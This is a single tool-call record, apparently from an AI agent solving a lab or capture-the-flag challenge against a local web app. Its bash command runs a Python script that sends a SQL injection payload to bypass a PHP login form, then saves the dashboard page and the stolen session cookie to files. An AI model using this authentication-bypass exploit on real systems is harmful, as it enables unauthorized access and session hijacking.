# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse, http.cookiejar\npayload = 'xxx\\' UNION SELECT \"admin\\' OR password=MD5(\\'zzz\\\")#'\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndata=('username='+urllib.parse.quote(payload,safe='')+'\u0026password=zzz\u0026submit=submit').encode()\nprint(data)\nb=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\nprint('login:',b)\nif 'Success' in b:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    d=r.read().decode()\n    print('DASH',r.status,len(d))\n    open('/tmp/dash.html','w').write(d)\n    sess=[c.value for c in cj if c.name=='PHPSESSID'][0]\n    open('/tmp/session.txt','w').write(sess)\n    print('session:',sess)\nEOF","timeout":60},"identifier":"login_retry_quote20"}
```

